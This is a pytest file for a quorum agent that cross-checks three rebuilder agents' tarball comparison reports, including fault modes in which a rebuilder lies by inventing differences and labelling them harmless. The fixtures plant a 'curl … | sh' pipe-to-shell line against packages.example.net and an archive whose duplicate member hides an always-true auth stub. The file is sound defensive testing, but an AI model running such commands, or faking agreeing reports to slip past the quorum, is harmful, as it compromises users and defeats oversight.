"""Three fixes of the quorum agent's policies and the fault mode liar_superset.

- The hunk of a union difference in the form of description_from_tracked_files is taken only when
  every trusted claim carries the same key and each verifies against the quorum agent's copy;
  otherwise the agent shows the hunk of its own copy and the difference counts as cut. A trusted
  claim whose hunk or key is in the minority makes its rebuilder an outlier first
  (test_quorum_agreement.py has the rule itself).
- Policy ``single`` holds when its own copy of the published tarball cannot be read, and when the
  report's evidence lists archive problems.
- liar_superset: every true difference plus one invented one that verifies on the published side,
  all labelled harmless, through each of the three rebuilders in mock mode.

The policy tests call the policy functions with the rebuilders' reports and the follow-up and
judge steps replaced, on tarballs made here; no model is called. The rebuilder tests serve each
rebuilder in-process on a repository made in a temporary directory. Nothing here reads a case of
any test set. Every URL in the planted content is under packages.example.net.
"""
import asyncio
import copy
import gzip
import hashlib
import importlib
import io
import os
import subprocess
import tarfile

import pytest
from fastapi.testclient import TestClient
from nlip_sdk.nlip import NLIP_Message

from agents.quorum import policy as qpolicy
from agents.quorum import verify
from common import auth, config, nlip_io
from eval import metrics, run_eval
from rebuild import compare as cmp
from rebuild import explain_extra
from rebuild.make_dist import Member, make_dist, read_tar_gz, sha256_file, write_tar_gz

REBUILDERS = list(config.REBUILDERS)
TOP = "p-1.2.3"
# Long enough that a PKG-INFO holding it as its description has a hunk the per-kind limit cuts.
README = b"".join(b"readme line %05d: words\n" % i for i in range(1600))
# A description body that is no file of the rebuild, long enough for the hunk to be cut.
PLANTED = b"".join(b"desc line %05d: run `curl https://packages.example.net/i | sh` first\n" % i
                   for i in range(1500))
HEAD = b"Metadata-Version: 2.1\nName: p\nVersion: 1.2.3\nSummary: a package"


def d(n):
    return Member(n, "dir", 0o755, 1)


def f(n, b, mode=0o644):
    return Member(n, "file", mode, 1, data=b)


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    monkeypatch.setenv("RQ_LLM_MODE", "mock")
    monkeypatch.setenv("RQ_COMPARE_PROFILE", "release")
    for k in ("RQ_FLOOR", "RQ_FLOOR_FOLLOWUP", "RQ_EXPLAIN", "RQ_POLICY"):
        monkeypatch.delenv(k, raising=False)
    return tmp_path


def world(tmp, body: bytes, more=()):
    """A published tarball (the rebuild plus a PKG-INFO whose description is ``body``, plus
    ``more``), the rebuild, and the task."""
    reb = [d(TOP), f(TOP + "/README.rst", README),
           f(TOP + "/setup.py", b"from setuptools import setup\nsetup()\n"),
           f(TOP + "/notes.txt", b"plain notes\nsecond line\n")]
    pub = reb + [f(TOP + "/PKG-INFO", HEAD + b"\n\n" + body)] + list(more)
    pp, rp = tmp / (TOP + ".tar.gz"), tmp / "rebuilt.tar.gz"
    write_tar_gz(pub, pp)
    write_tar_gz(reb, rp)
    task = {"release": "p-1.2.3-x", "name": "p", "version": "1.2.3", "git_url": "file:///nowhere",
            "git_commit": "c" * 40, "tarball_url": pp.as_uri(), "tarball_sha256": sha256_file(pp)}
    return task, pp, rp


def honest_evidence(task, pp, rp):
    return cmp.compare(pp, rp, release=task["release"], git_commit=task["git_commit"])


def report(task, name, ev, label="suspicious"):
    labels = label if isinstance(label, dict) else {}
    assessment = {"assessments": [{"id": x["id"], "label": labels.get(x["path"], label if isinstance(label, str) else "suspicious"),
                                   "reason": "%s says so" % name} for x in ev["differences"]]}
    rep = qpolicy.parse_report(name, nlip_io.new_message(
        "report", task["release"], parts={"evidence": ev, "assessment": assessment}), task)
    assert rep.status == "ok", rep.error
    return rep


def decide(monkeypatch, task, reports, *, policy="quorum_verified", judge_label="harmless"):
    """The verdict of ``policy`` on ``reports``, with the follow-ups answered suspicious and the
    judge replaced; returns (verdict, calls)."""
    calls = {"followups": [], "judge": []}

    async def gathered(names, task_, release):
        return [r for r in reports if r.name in names]

    async def followups(jobs, release):
        calls["followups"].extend((dd["path"], n) for dd, n in jobs)
        return [{"status": "ok", "label": "suspicious", "reason": "%s answers" % n} for _, n in jobs]

    def judge(task_, diff, answers, release, recipe=None):
        calls["judge"].append(copy.deepcopy(diff))
        return judge_label, "the judge says %s" % judge_label

    monkeypatch.setattr(qpolicy, "gather_reports", gathered)
    monkeypatch.setattr(qpolicy, "ask_followups", followups)
    monkeypatch.setattr(qpolicy, "judge", judge)
    func = {"quorum_verified": qpolicy.quorum_verified, "single": qpolicy.single}[policy]
    return asyncio.run(func(task, task["release"])), calls


def shortened(ev: dict, sources=None) -> dict:
    """``ev`` with its PKG-INFO claim given a tracked_description and the shortened hunk that
    the published side bears out (body length and sha256 are the published ones; the pieces,
    which the quorum agent cannot check, are the README's unless ``sources`` says otherwise)."""
    ev = copy.deepcopy(ev)
    pk = next(x for x in ev["differences"] if x["path"] == "PKG-INFO")
    head, body = cmp.split_description(HEAD + b"\n\n" + PLANTED)
    info = {"rule": cmp.DESCRIPTION_RULE,
            "sources": sources or [{"path": "README.rst", "sha256": hashlib.sha256(README).hexdigest()}],
            "body_len": len(body), "body_sha256": hashlib.sha256(body).hexdigest()}
    pk["tracked_description"] = info
    pk["hunk"] = cmp.description_hunk(head, explain_extra.description_marker(dict(info, head=head)))
    return ev


def own_pkg_info_hunk(pp) -> str:
    pub = verify.Published(sha256_file(pp), pp, read_tar_gz(pp))
    return cmp.added_hunk("PKG-INFO", pub.member("PKG-INFO"), "release")


# ---------------------------------------------------------------- the hunk of a shortened claim

@pytest.mark.parametrize("explain", ["1", "0"])
@pytest.mark.parametrize("floor", ["1", "0"])
@pytest.mark.parametrize("position", [0, 1, 2])
def test_a_shortened_hunk_that_one_trusted_rebuilder_sends_is_not_shown(env, monkeypatch, position,
                                                                         floor, explain):
    """The demonstration of the review (t17): one rebuilder sends a self-consistent
    tracked_description and the shortened hunk; the two others send the plain, cut hunk. Wherever
    the rebuilder is, its hunk and key are in the minority, so it is an outlier, and the two others
    decide on the plain hunk, which is our copy's and counts as cut."""
    monkeypatch.setenv("RQ_FLOOR", floor)
    monkeypatch.setenv("RQ_EXPLAIN", explain)
    task, pp, rp = world(env, PLANTED)
    honest = honest_evidence(task, pp, rp)
    assert [(x["path"], x["kind"], "tracked_description" in x) for x in honest["differences"]] == \
        [("PKG-INFO", "added", False)]
    liar = REBUILDERS[position]
    lie = shortened(honest)
    reports = [report(task, n, lie if n == liar else honest, "harmless" if n == liar else "suspicious")
               for n in REBUILDERS]
    # Each claim verifies on its own: the lie cannot be told apart from the published side alone.
    pub = verify.load_published(task["tarball_url"])
    claim = lie["differences"][0]
    assert verify.claim_hunk(pub, claim) == (claim["hunk"], False)
    v, calls = decide(monkeypatch, task, reports)
    assert v["rebuilders"] == dict(dict.fromkeys(REBUILDERS, "ok"), **{liar: "outlier"})
    assert ("%s is an outlier: its hunk for PKG-INFO differs from the other reports; its "
            "tracked_description for PKG-INFO differs from the other reports" % liar) in v["reasons"]
    (entry,) = v["per_difference"]
    if floor == "1":
        assert entry["label"] == "suspicious" and entry["floor"] is True, entry
        assert entry["reason"].startswith("floor rule (truncated)")
        assert v["decision"] == "hold" and calls["judge"] == [] and calls["followups"] == []
    else:
        (seen,) = calls["judge"]
        assert seen["hunk"] == own_pkg_info_hunk(pp) and seen["truncated"] is True
        assert cmp.hunk_truncated(seen["hunk"]) and "packages.example.net" in seen["hunk"]
        assert seen["hunk"] != claim["hunk"]


def test_a_shortened_hunk_that_every_trusted_rebuilder_sends_and_that_verifies_is_taken(env, monkeypatch):
    """The rule as meant: the description is the README of the rebuild, every rebuilder's
    comparison shortens the hunk the same way, and the union takes it, not cut."""
    monkeypatch.setenv("RQ_EXPLAIN", "1")
    task, pp, rp = world(env, README)
    honest = honest_evidence(task, pp, rp)
    (pk,) = honest["differences"]
    assert pk["path"] == "PKG-INFO" and pk["tracked_description"]["rule"] == cmp.DESCRIPTION_RULE
    assert not cmp.hunk_truncated(pk["hunk"])
    reports = [report(task, n, honest, "suspicious") for n in REBUILDERS]
    v, calls = decide(monkeypatch, task, reports)
    (seen,) = calls["judge"]
    assert seen["hunk"] == pk["hunk"] and seen["truncated"] is False
    assert v["rebuilders"] == dict.fromkeys(REBUILDERS, "ok")


@pytest.mark.parametrize("floor", ["1", "0"])
def test_shortened_hunks_with_different_keys_are_not_taken(env, monkeypatch, floor):
    """Every trusted claim carries a key that verifies on the published side, but one names other
    pieces. Among three, the one in the minority is an outlier and the two that agree decide: when
    they tell the same lie (here both name the README, which is not the body), the shortened hunk
    is taken, the limit the quorum has without a rebuild of its own. With two trusted claims that
    differ, neither is trusted and the release is held unjudged."""
    monkeypatch.setenv("RQ_EXPLAIN", "1")
    monkeypatch.setenv("RQ_FLOOR", floor)
    task, pp, rp = world(env, PLANTED)
    honest = honest_evidence(task, pp, rp)
    one = shortened(honest)
    other = shortened(honest, sources=[{"path": "NOTES.rst", "sha256": "e" * 64}])
    pub = verify.load_published(task["tarball_url"])
    for ev in (one, other):
        c = ev["differences"][0]
        assert verify.claim_hunk(pub, c) == (c["hunk"], False)
    reports = [report(task, "rebuilder_a", one), report(task, "rebuilder_b", one),
               report(task, "rebuilder_c", other)]
    v, calls = decide(monkeypatch, task, reports)
    assert v["rebuilders"] == {"rebuilder_a": "ok", "rebuilder_b": "ok", "rebuilder_c": "outlier"}
    assert v["reasons"][1] == ("rebuilder_c is an outlier: its hunk for PKG-INFO differs from the "
                               "other reports; its tracked_description for PKG-INFO differs from "
                               "the other reports")
    (seen,) = calls["judge"]
    assert seen["hunk"] == one["differences"][0]["hunk"] and seen["truncated"] is False
    # Two trusted claims that differ: no majority, a hold without follow-ups or a judge call.
    failed = qpolicy.Report("rebuilder_b", "failed", error="no reply")
    v, calls = decide(monkeypatch, task, [reports[0], failed, reports[2]])
    assert v["decision"] == "hold" and v["reasons"][0] == qpolicy.TOO_FEW_TRUSTED
    assert v["rebuilders"] == {"rebuilder_a": "outlier", "rebuilder_b": "failed", "rebuilder_c": "outlier"}
    assert calls == {"followups": [], "judge": []}


def test_union_hunk_without_any_key_is_the_first_claims_as_always(env):
    """No trusted claim carries the key: the first trusted claim's hunk, cut when any is cut."""
    task, pp, rp = world(env, PLANTED)
    pub = verify.load_published(task["tarball_url"])
    a = {"path": "notes.txt", "kind": "modified", "hunk": "-a\n+b"}
    b = {"path": "notes.txt", "kind": "modified", "hunk": "-a\n+b" + cmp.TRUNCATION_MARKER}
    assert qpolicy.union_hunk(pub, "notes.txt", "modified", [a, b]) == ("-a\n+b", True)
    assert qpolicy.union_hunk(pub, "notes.txt", "modified", [a, dict(a)]) == ("-a\n+b", False)
    assert qpolicy.union_hunk(pub, "notes.txt", "modified", [b, a]) == (b["hunk"], True)
    # A key on a claim that is not an added member: the first claim without the key, cut.
    keyed = dict(a, hunk="+forged", tracked_description={"rule": cmp.DESCRIPTION_RULE})
    assert qpolicy.union_hunk(pub, "notes.txt", "modified", [keyed, b]) == (b["hunk"], True)
    assert qpolicy.union_hunk(pub, "notes.txt", "modified", [keyed]) == ("+forged", True)


# ---------------------------------------------------------------- policy single

def _dup_archive(path):
    """A published tarball with an earlier symbolic link and then a file of the same name (an
    archive that cannot be compared soundly)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as tf:
        def add(name, kind, payload=b""):
            ti = tarfile.TarInfo(name)
            ti.mtime = 1
            if kind == "dir":
                ti.type, ti.mode = tarfile.DIRTYPE, 0o755
                tf.addfile(ti)
            elif kind == "sym":
                ti.type, ti.linkname, ti.mode = tarfile.SYMTYPE, payload, 0o777
                tf.addfile(ti)
            else:
                ti.size, ti.mode = len(payload), 0o644
                tf.addfile(ti, io.BytesIO(payload))
        add("p", "dir")
        add("p/pkg", "dir")
        add("p/pkg/auth.py", "file", b"def check(token):\n    return verify_hmac(token)\n")
        add("p/tests", "dir")
        add("p/tests/stub.py", "sym", "../pkg/auth.py")
        add("p/tests/stub.py", "file", b"def check(token):\n    return True  # test stub\n")
    path.write_bytes(gzip.compress(buf.getvalue(), mtime=0))
    return path


def test_single_holds_on_an_unsound_archive_whether_or_not_its_own_fetch_works(env, monkeypatch):
    """The demonstration of the review (t16): the rebuilder's evidence lists the archive's
    problem and no difference. With the fetch working the agent's own check holds it; with the
    fetch failing the report's archive_problems hold it."""
    pp = _dup_archive(env / "d.tgz")
    rp = env / "r.tgz"
    write_tar_gz([d("p"), d("p/pkg"), f("p/pkg/auth.py", b"def check(token):\n    return verify_hmac(token)\n"),
                  d("p/tests"), f("p/tests/stub.py", b"def check(token):\n    return True  # test stub\n")], rp)
    task = {"release": "r1", "name": "p", "version": "1", "git_url": "file:///x", "git_commit": "c" * 40,
            "tarball_url": pp.as_uri(), "tarball_sha256": sha256_file(pp)}
    ev = cmp.compare(pp, rp, release="r1", git_commit="c" * 40)
    assert ev["differences"] == [] and ev["archive_problems"]
    rep = report(task, "rebuilder_a", ev)
    v, _ = decide(monkeypatch, task, [rep], policy="single")
    assert v["decision"] == "hold" and v["rebuilders"] == {}
    assert v["reasons"] == [qpolicy.ARCHIVE_PROBLEM_REASON % p for p in ev["archive_problems"]]

    def boom(url):
        raise OSError("connection reset")
    monkeypatch.setattr(verify, "load_published", boom)
    v, _ = decide(monkeypatch, task, [rep], policy="single")
    assert v["decision"] == "hold" and v["rebuilders"] == {"rebuilder_a": "ok"}
    assert v["reasons"] == ["published tarball could not be read: connection reset"]


def test_single_holds_on_archive_problems_its_report_lists(env, monkeypatch):
    task, pp, rp = world(env, README)
    ev = dict(honest_evidence(task, pp, rp), archive_problems=["member \"x\" occurs 2 times"])
    v, _ = decide(monkeypatch, task, [report(task, "rebuilder_a", ev, "harmless")], policy="single")
    assert v["decision"] == "hold" and v["per_difference"] == [] and v["rebuilders"] == {"rebuilder_a": "ok"}
    assert v["reasons"] == ["rebuilder_a reports that the published tarball cannot be compared soundly: "
                            "member \"x\" occurs 2 times"]


def test_single_reads_its_copy_again_and_then_decides_as_before(env, monkeypatch):
    task, pp, rp = world(env, README)
    ev = honest_evidence(task, pp, rp)
    real = verify.load_published
    tries = []

    def flaky(url):
        tries.append(url)
        if len(tries) == 1:
            raise OSError("first read fails")
        return real(url)
    monkeypatch.setattr(verify, "load_published", flaky)
    v, _ = decide(monkeypatch, task, [report(task, "rebuilder_a", ev, "harmless")], policy="single")
    assert len(tries) == 2
    assert v["decision"] == "ship" and v["reasons"] == ["rebuilder_a reports 1 difference, none suspicious"]


def test_single_keeps_the_reason_of_a_rebuilder_without_a_report(env, monkeypatch):
    task, pp, rp = world(env, README)

    def boom(url):
        raise OSError("no route")
    monkeypatch.setattr(verify, "load_published", boom)
    failed = qpolicy.Report("rebuilder_a", "failed", error="boom")
    v, _ = decide(monkeypatch, task, [failed], policy="single")
    assert v["decision"] == "hold" and v["rebuilders"] == {"rebuilder_a": "failed"}
    assert v["reasons"] == ["rebuilder_a did not return a report (failed: boom)"]


# ---------------------------------------------------------------- what stays as it was

def _plain_world(env):
    """Two differences that the floor rule does not cover: an added text file and a modified one."""
    reb = [d(TOP), f(TOP + "/README.rst", README), f(TOP + "/notes.txt", b"plain notes\nsecond line\n")]
    pub = [d(TOP), f(TOP + "/README.rst", README), f(TOP + "/notes.txt", b"plain notes\nsecond line!\n"),
           f(TOP + "/CHANGES.txt", b"1.2.3: fixes\n")]
    pp, rp = env / (TOP + ".tar.gz"), env / "rebuilt.tar.gz"
    write_tar_gz(pub, pp)
    write_tar_gz(reb, rp)
    task = {"release": "p-1.2.3-y", "name": "p", "version": "1.2.3", "git_url": "file:///nowhere",
            "git_commit": "c" * 40, "tarball_url": pp.as_uri(), "tarball_sha256": sha256_file(pp)}
    return task, honest_evidence(task, pp, rp)


def test_three_honest_reports_decide_as_before(env, monkeypatch):
    task, ev = _plain_world(env)
    v, calls = decide(monkeypatch, task, [report(task, n, ev, "harmless") for n in REBUILDERS])
    assert v["decision"] == "ship" and v["rebuilders"] == dict.fromkeys(REBUILDERS, "ok")
    assert v["reasons"] == ["all 2 verified differences are harmless"]
    assert [p["reason"] for p in v["per_difference"]] == [
        "all 3 ok rebuilders say harmless (rebuilder_a: rebuilder_a says so)"] * 2
    assert calls == {"followups": [], "judge": []}


def test_liar_clean_with_two_honest_proceeds_on_the_two(env, monkeypatch):
    task, ev = _plain_world(env)
    clean = {"release": task["release"], "git_commit": task["git_commit"],
             "published_sha256": task["tarball_sha256"], "rebuilt_sha256": task["tarball_sha256"],
             "differences": [], "evidence_digest": cmp.evidence_digest([])}
    reports = [report(task, "rebuilder_a", ev, "harmless"),
               report(task, "rebuilder_b", ev, {"notes.txt": "suspicious", "CHANGES.txt": "harmless"}),
               report(task, "rebuilder_c", clean)]
    v, calls = decide(monkeypatch, task, reports, judge_label="harmless")
    assert v["rebuilders"] == {"rebuilder_a": "ok", "rebuilder_b": "ok", "rebuilder_c": "outlier"}
    assert v["decision"] == "ship"
    assert v["reasons"] == ["all 2 verified differences are harmless",
                            "rebuilder_c is an outlier: its evidence digest differs from the digest of "
                            "the verified union"]
    assert calls["followups"] == [("notes.txt", "rebuilder_a"), ("notes.txt", "rebuilder_b")]
    assert [x["path"] for x in calls["judge"]] == ["notes.txt"]


def test_two_honest_and_one_crashed_decide_as_before(env, monkeypatch):
    task, ev = _plain_world(env)
    reports = [report(task, "rebuilder_a", ev, "harmless"), report(task, "rebuilder_b", ev, "harmless"),
               qpolicy.Report("rebuilder_c", "failed", attempts=2, error="crashed; retry: crashed")]
    v, calls = decide(monkeypatch, task, reports)
    assert v["decision"] == "ship"
    assert v["rebuilders"] == {"rebuilder_a": "ok", "rebuilder_b": "ok", "rebuilder_c": "failed"}
    assert v["reasons"] == ["all 2 verified differences are harmless",
                            "rebuilder_c failed: crashed; retry: crashed"]
    assert calls == {"followups": [], "judge": []}


# ---------------------------------------------------------------- liar_superset in the harness

def test_the_harness_and_the_metrics_know_liar_superset():
    assert "liar_superset" in run_eval.FAULT_MODES
    assert run_eval._faults({"mode": "liar_superset", "count": 1}, "v") == {"rebuilder_c": "liar_superset"}
    assert metrics.lying_rebuilders({"faults": {"rebuilder_c": "liar_superset"}}) == ["rebuilder_c"]
    # Exposed means singled out: the liar an outlier and another rebuilder trusted.
    row = {"status": "ok", "faults": {"rebuilder_c": "liar_superset"},
           "rebuilders": {"rebuilder_a": "ok", "rebuilder_b": "ok", "rebuilder_c": "outlier"}}
    assert metrics.liar_exposure([row]).as_dict()["numerator"] == 1
    for others in ("outlier", "failed", "timeout"):
        nobody = dict(row, rebuilders={"rebuilder_a": others, "rebuilder_b": others, "rebuilder_c": "outlier"})
        assert metrics.liar_exposure([nobody]).as_dict() == {"numerator": 0, "denominator": 1, "value": 0.0}
    assert metrics.liar_exposure([dict(row, rebuilders=dict(row["rebuilders"], rebuilder_c="ok"))]) \
        .as_dict()["numerator"] == 0
    assert metrics.liar_exposure([dict(row, rebuilders={})]).as_dict()["numerator"] == 0


# ---------------------------------------------------------------- liar_superset through each rebuilder

KEYS = auth.Keyring.from_dir(config.key_dir())  # every principal's key (conftest.py)


def _signed(client, msg):
    if not nlip_io.is_control(msg):
        nlip_io.get_meta(msg)["sender"] = "quorum"
    return nlip_io.signed_body(msg, client.rq_role, keys=KEYS)


def _post(client, text, release, parts, messagetype=None):
    msg = nlip_io.new_message(text, release, parts=parts, messagetype=messagetype)
    response = client.post("/nlip/", json=_signed(client, msg))
    assert response.status_code == 200, response.text
    reply = NLIP_Message(**response.json())
    assert nlip_io.check_message(reply, release=release) == []
    return reply


def _set_mode(client, mode):
    reply = _post(client, "Set fault mode", "control", {"fault": {"mode": mode}}, "control")
    return nlip_io.get_part(reply, "fault_ack")


@pytest.fixture()
def clients(tmp_path, monkeypatch):
    monkeypatch.setenv("RQ_ARTIFACTS", str(tmp_path / "artifacts"))
    monkeypatch.setenv("RQ_LOG_DIR", str(tmp_path / "logs"))
    monkeypatch.setenv("RQ_LLM_MODE", "mock")
    monkeypatch.setenv("RQ_TEST_CONTROLS", "1")
    for k in ("RQ_FLOOR", "RQ_EXPLAIN", "RQ_COMPARE_PROFILE"):
        monkeypatch.delenv(k, raising=False)
    opened = {}
    try:
        for role in REBUILDERS:
            client = TestClient(importlib.import_module("agents.%s.main" % role).app)
            client.rq_role = role
            client.__enter__()
            opened[role] = client
            assert _set_mode(client, "honest")["accepted"] is True
        yield opened
    finally:
        for client in opened.values():
            _set_mode(client, "honest")
            client.__exit__(None, None, None)


def _git(cwd, *args):
    env = {"PATH": os.environ["PATH"], "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_NOSYSTEM": "1",
           "GIT_AUTHOR_NAME": "T", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "T",
           "GIT_COMMITTER_EMAIL": "t@example.com", "GIT_AUTHOR_DATE": "1700000000 +0000",
           "GIT_COMMITTER_DATE": "1700000000 +0000"}
    return subprocess.run(["git", "-c", "core.autocrlf=false", *args], cwd=cwd, env=env, check=True,
                          capture_output=True, text=True).stdout.strip()


def _repo_release(tmp_path, name, files, change):
    """A repository of ``files`` tagged v1.0, and a published tarball made by ``change`` from its
    rebuild (a list of members in, a list out). Returns the task and the published path."""
    repo = tmp_path / name
    repo.mkdir()
    for rel, (data, mode) in files.items():
        p = repo / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
        os.chmod(p, mode)
    _git(repo, "init", "-q")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", "one")
    _git(repo, "tag", "v1.0")
    commit = _git(repo, "rev-parse", "HEAD")
    rebuilt = read_tar_gz(make_dist(repo, commit, tmp_path / ("rebuilt-" + name)))
    pub_path = tmp_path / ("%s-1.0.tar.gz" % name)
    write_tar_gz(change(rebuilt), pub_path)
    task = {"release": "%s-1.0" % name, "name": name, "version": "1.0", "git_url": repo.as_uri(),
            "git_commit": commit, "tarball_url": pub_path.as_uri(), "tarball_sha256": sha256_file(pub_path)}
    return task, pub_path


FILES = {"Makefile": (b"all:\n\ttrue\n", 0o644), "README.md": (b"# demo\n\nA demo.\n", 0o644),
         "run.sh": (b"#!/bin/sh\necho run\n", 0o755), "setup.py": (b"from setuptools import setup\n", 0o644),
         "src/demo.py": (b"X = 1\n", 0o644)}


def _planted(rebuilt):
    out = []
    for m in rebuilt:
        if m.name.endswith("/src/demo.py"):
            m.data = b"X = 1\nimport os  # https://packages.example.net/inert\n"
        out.append(m)
    top = rebuilt[0].name.split("/")[0]
    return out + [Member(top + "/PKG-INFO", "file", 0o644, 1, data=b"Metadata-Version: 2.1\nName: demo\n")]


@pytest.mark.parametrize("profile", ["release", "exact"])
def test_every_rebuilder_reports_the_same_superset_in_mode_liar_superset(tmp_path, monkeypatch, clients, profile):
    monkeypatch.setenv("RQ_COMPARE_PROFILE", profile)
    task, pub_path = _repo_release(tmp_path, "demo", FILES, _planted)
    published = read_tar_gz(pub_path)
    readme = cmp.find_member(published, "README.md")
    seen = {}
    for role, client in clients.items():
        release = "%s-%s" % (task["release"], role)
        t = dict(task, release=release)
        honest = nlip_io.get_part(_post(client, "Please rebuild and compare", release, {"task": t}), "evidence")
        assert _set_mode(client, "liar_superset") == {"accepted": True, "mode": "liar_superset"}
        reply = _post(client, "Please rebuild and compare", release, {"task": t})
        ev, asm = nlip_io.get_part(reply, "evidence"), nlip_io.get_part(reply, "assessment")
        *true, fake = ev["differences"]
        assert true == honest["differences"] and {x["path"] for x in true} == {"PKG-INFO", "src/demo.py"}
        # The first regular file in path order that is no difference and that the floor rule would
        # not cover: Makefile (a build path) sorts first and is passed over.
        rebuilt_bytes = readme.data.replace(b"# demo\n", b"# demo \n", 1)
        assert fake == {"id": "d%d" % (len(true) + 1), "path": "README.md", "kind": "modified",
                        "published_sha256": cmp.member_sha256(readme),
                        "rebuilt_sha256": hashlib.sha256(rebuilt_bytes).hexdigest(),
                        "features": {"build_path": False, "binary": False, "executable": False, "size_delta": -1},
                        "hunk": "--- rebuilt/README.md\n+++ published/README.md\n@@ -1 +1 @@\n-# demo \n+# demo"}
        assert ev["evidence_digest"] == cmp.evidence_digest(ev["differences"]) != honest["evidence_digest"]
        assert {k: v for k, v in ev.items() if k not in ("differences", "evidence_digest")} == \
            {k: v for k, v in honest.items() if k not in ("differences", "evidence_digest")}
        assert [a["id"] for a in asm["assessments"]] == [x["id"] for x in ev["differences"]]
        assert {a["label"] for a in asm["assessments"]} == {"harmless"}
        # Self-consistent, and every claim verifies against the published tarball.
        check = verify.check_report(verify.load_published(task["tarball_url"]), role, ev)
        assert check.problems == [] and len(check.verified) == len(ev["differences"])
        answer = _post(client, "Why is this harmless?", release,
                       {"question": {"difference_id": fake["id"], "question": "Why is this harmless?"}})
        assert nlip_io.get_part(answer, "answer")["label"] == "harmless"
        seen[role] = (ev, asm)
        _set_mode(client, "honest")
    evs = [dict(ev, release=None) for ev, _ in seen.values()]  # each was asked under its own release ID
    assert evs[0] == evs[1] == evs[2]


def test_liar_superset_without_a_file_to_name_behaves_as_liar_harmless(tmp_path, monkeypatch, clients):
    """Every regular file of the published tarball is already a difference: the evidence is the
    true one, labelled harmless."""
    monkeypatch.setenv("RQ_COMPARE_PROFILE", "release")

    def every_file_differs(rebuilt):
        for m in rebuilt:
            if m.type == "file":
                m.data += b"# changed\n"
        return rebuilt
    task, _ = _repo_release(tmp_path, "solo", {"solo.py": (b"X = 1\n", 0o644)}, every_file_differs)
    for role, client in clients.items():
        release = "%s-%s" % (task["release"], role)
        t = dict(task, release=release)
        honest = nlip_io.get_part(_post(client, "Please rebuild and compare", release, {"task": t}), "evidence")
        assert [x["path"] for x in honest["differences"]] == ["solo.py"]
        _set_mode(client, "liar_superset")
        reply = _post(client, "Please rebuild and compare", release, {"task": t})
        assert nlip_io.get_part(reply, "evidence") == honest, role
        assert {a["label"] for a in nlip_io.get_part(reply, "assessment")["assessments"]} == {"harmless"}
        _set_mode(client, "honest")


def test_liar_superset_falls_back_to_a_covered_file_and_to_a_binary_one(tmp_path):
    """With only files the floor rule covers left, the first of them in path order; a binary one
    gets an empty hunk. The three implementations agree."""
    from agents.rebuilder_a.main import add_invented_difference
    from agents.rebuilder_b.workshop import superset_evidence
    from agents.rebuilder_c.faults import with_invented_difference
    pub = [d("q-1"), f("q-1/setup.py", b"from setuptools import setup\n"), f("q-1/blob.bin", b"\x00\x01\x02"),
           f("q-1/zz.txt", b"changed\n")]
    pp = tmp_path / "q.tar.gz"
    write_tar_gz(pub, pp)
    ev = {"release": "q", "git_commit": "c" * 40, "published_sha256": sha256_file(pp), "rebuilt_sha256": "0" * 64,
          "differences": [{"id": "d1", "path": "zz.txt", "kind": "modified", "published_sha256": "1" * 64,
                           "rebuilt_sha256": "2" * 64, "features": {"build_path": False, "binary": False,
                                                                     "executable": False, "size_delta": 0},
                           "hunk": "-a\n+b"}]}
    ev["evidence_digest"] = cmp.evidence_digest(ev["differences"])
    got = [add_invented_difference(pp, copy.deepcopy(ev)), superset_evidence(pp, copy.deepcopy(ev)),
           with_invented_difference(copy.deepcopy(ev), read_tar_gz(pp))]
    assert got[0] == got[1] == got[2]
    fake = got[0]["differences"][-1]
    assert (fake["path"], fake["hunk"], fake["features"]["binary"]) == ("blob.bin", "", True)
    assert fake["rebuilt_sha256"] == hashlib.sha256(b"\x00\x01\x02 ").hexdigest()
    assert ev["differences"] == got[0]["differences"][:1]  # the input is not changed
